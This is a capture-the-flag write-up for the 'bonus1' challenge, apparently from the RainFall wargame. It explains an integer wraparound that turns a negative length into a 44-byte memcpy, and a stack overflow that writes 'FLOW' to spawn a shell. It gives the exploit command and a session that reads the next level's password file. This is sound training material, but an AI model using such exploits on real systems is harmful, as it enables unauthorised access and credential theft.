### Source code (decompiled)

```c
int32_t main(int32_t argc, char** argv, char** envp)
{
    int32_t eax_3 = atoi(argv[1]);
    
    if (eax_3 > 9)
        return 1;
    
    void var_3c;
    memcpy(&var_3c, argv[2], eax_3 << 2);
    
    if (eax_3 == 0x574f4c46)
        execl("/bin/sh", "sh", 0);
    
    return 0;
}
```

### 1. Vulnerability analysis

The `bonus1` challenge combines an **integer underflow** with a **stack buffer overflow**. The goal is to bypass the size check on `argv[1]` and overwrite a local variable so that the program calls `execl("/bin/sh", ...)`.

At a high level:

- `atoi(argv[1])` converts the first argument to an integer (`eax_3`).
- It checks whether `eax_3 > 9`. If so, the program returns immediately.
- It computes `eax_3 << 2` (multiplication by 4) and uses that as the third argument to `memcpy`.
- `memcpy(&var_3c, argv[2], eax_3 << 2)` copies data from `argv[2]` into a buffer on the stack.
- Later, the program checks:

  ```c
  if (eax_3 == 0x574f4c46)  // 'FLOW'
      execl("/bin/sh", "sh", 0);
  ```

The key trick is that the same stack slot that initially holds the result of `atoi(argv[1])` is **later reinterpreted** as the value compared against `0x574f4c46` (`'FLOW'`).

So this variable has a “double life”:

- First: as the loop/control variable checked against `9`.
- Second: as the value we want to turn into `'FLOW'` by overflowing the buffer.

### 2. Exploit strategy – integer underflow + overflow

We cannot pass a positive number larger than `9`, or the program exits. However, we *can* pass a **large negative number**:

- The comparison uses “greater than 9”, so **any negative value** passes the check.
- Later, when `eax_3` is multiplied by `4`, the result is computed in 32‑bit arithmetic and can **wrap around** into a small positive value due to integer overflow.

We want `memcpy` to copy enough bytes to:

- Reach the saved `eax_3` slot on the stack.
- Overwrite it with the bytes `"FLOW"` (`0x46 0x4c 0x4f 0x57` → `0x574f4c46` in little endian).

From the stack layout we know:

- The buffer begins at `0x14(%esp)`.
- The target variable is at `0x3c(%esp)`.

So the distance is:

```text
0x3c - 0x14 = 0x28 = 40 bytes
```

We need:

- 40 bytes of padding to reach the variable.
- +4 bytes for the `"FLOW"` value.

Total copy size: **44 bytes**.

`memcpy` is called with `size = eax_3 << 2`. We want:

```text
eax_3 * 4 == 44  (mod 2^32)
```

Solve this in 32‑bit arithmetic:

```text
(2^32 + 44) / 4 = 1073741835
```

Interpreted as a signed 32‑bit integer, this is:

```text
1073741835 - 4294967296 = -1073741813
```

So passing `-1073741813` as `argv[1]` will:

- Be **less than or equal to 9**, so it passes the check.
- After the `<< 2`, produce an effective length of **44 bytes**.

### 3. Exploit execution

- **Argument 1**: `-1073741813` (bypasses the `> 9` check and gives us a 44‑byte copy).
- **Argument 2**: 40 dummy characters of padding followed by `"FLOW"`.

```bash
./bonus1 -1073741813 "$(python -c 'print \"A\"*40 + \"FLOW\"')"
```

This causes:

- The first 40 bytes (`"A"*40`) to fill the buffer.
- The last 4 bytes (`"FLOW"`) to land exactly on the stack slot where the original `eax_3` value was stored.

### 4. Why it works

- The program accepts `-1073741813` because it is less than or equal to 9.
- The `lea`/shift instruction effectively computes `-1073741813 * 4` in 32‑bit arithmetic, which overflows to `44`.
- `memcpy` copies **44 bytes** from your second argument into the stack buffer.
- The last 4 bytes overwrite the original integer with `0x574f4c46` (`"FLOW"`).
- The final comparison `eax_3 == 0x574f4c46` succeeds, and `execl("/bin/sh", "sh", 0)` is called.

### 5. Example session

```bash
bonus1@RainFall:~$ ./bonus1 -1073741813 "$(python -c 'print \"A\"*40 + \"FLOW\"')"
$ ls
ls: cannot open directory .: Permission denied
$ whoami
bonus2
$ pwd
/home/user/bonus1
$ cat /home/user/bonus2/.pass
579bd19263eb8655e4cf7b742d75edf8c38226925d78db8163506f5191825245
```
